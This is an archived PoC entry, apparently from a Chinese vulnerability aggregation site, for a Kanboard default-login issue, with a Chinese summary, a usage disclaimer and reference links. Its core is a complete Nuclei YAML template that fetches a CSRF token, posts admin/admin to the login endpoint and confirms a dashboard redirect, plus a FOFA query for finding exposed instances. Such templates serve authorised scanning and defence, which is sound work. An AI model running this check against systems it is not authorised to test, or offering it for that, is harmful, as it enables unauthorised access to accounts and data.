---
title: 'kanboard-default-login: Kanboard - Default Login'
cve: ''
severity: 高危
type: ''
vendor: kanboard
product: Kanboard
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/kanboard-default-login.yaml
biupoc_url: https://poc.biu.life/ti/fUuBJCPVH23_O0cgNaPc6wv3qmif4Uu_rpdGLi_Q47hhrWoT43Oo5o5bcZvrdDDNN_LNTivr883Bg3v7
references:
- https://github.com/JoshMorrison99/my-nuceli-templates/blob/main/kanboard-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/kanboard-default-login.yaml
- https://docs.kanboard.org/v1/admin/installation/
- https://kanboard.discourse.group/t/admin-password-account/321
- https://kanboard.discourse.group/t/sign-in-details-required/2759
- https://forums.unraid.net/topic/101469-support-kanboard-docker/
- https://github.com/projectdiscovery/nuclei-templates/issues/8247
- https://docs.kanboard.org/v1/admin/cli/
- https://blog.ayjc.net/posts/kanboard/
- https://github.com/kanboard/kanboard/blob/main/config.default.php
---

# kanboard-default-login: Kanboard - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fUuBJCPVH23_O0cgNaPc6wv3qmif4Uu_rpdGLi_Q47hhrWoT43Oo5o5bcZvrdDDNN_LNTivr883Bg3v7) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Kanboard
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Kanboard contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: kanboard-default-login

info:
  name: Kanboard - Default Login
  author: shelled
  severity: high
  description: Kanboard contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://twitter.com/0x_rood/status/1607068644634157059
    - https://github.com/kanboard/kanboard
    - https://docs.kanboard.org/v1/admin/installation/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:kanboard:kanboard:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    fofa-query: app="Kanboard"
    product: kanboard
    vendor: kanboard
  tags: default-login,kanboard,vuln

http:
  - raw:
      - |
        GET /?controller=AuthController&action=login HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /?controller=AuthController&action=check HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{user}}&password={{pass}}&csrf_token={{csrf_token}}

    attack: pitchfork
    payloads:
      user:
        - admin
      pass:
        - admin

    extractors:
      - type: regex
        name: csrf_token
        part: body
        group: 1
        regex:
          - "hidden\" name=\"csrf_token\" value=\"([0-9a-z]+)\""
        internal: true
    matchers:
      - type: dsl
        dsl:
          - contains(location, 'controller=DashboardController&action=show')
          - status_code == 302
        condition: and
# digest: 4a0a00473045022100d96e3a1f9fb463d8ef7d18985a8f16b4849625ee92f0968e70c05fb2addbbd28022039348cf495d5e4037bf1c644226e99ff7e8889b101fbeb8d02a81861e5ef9b5d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_kanboard-default-login-kanboard-default-login.yaml`](../../pocs/2025/2025_kanboard-default-login-kanboard-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/kanboard-default-login.yaml
- https://github.com/JoshMorrison99/my-nuceli-templates/blob/main/kanboard-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/kanboard-default-login.yaml
- https://docs.kanboard.org/v1/admin/installation/
- https://kanboard.discourse.group/t/admin-password-account/321
- https://kanboard.discourse.group/t/sign-in-details-required/2759
- https://forums.unraid.net/topic/101469-support-kanboard-docker/
- https://github.com/projectdiscovery/nuclei-templates/issues/8247
- https://docs.kanboard.org/v1/admin/cli/
- https://blog.ayjc.net/posts/kanboard/
- https://github.com/kanboard/kanboard/blob/main/config.default.php
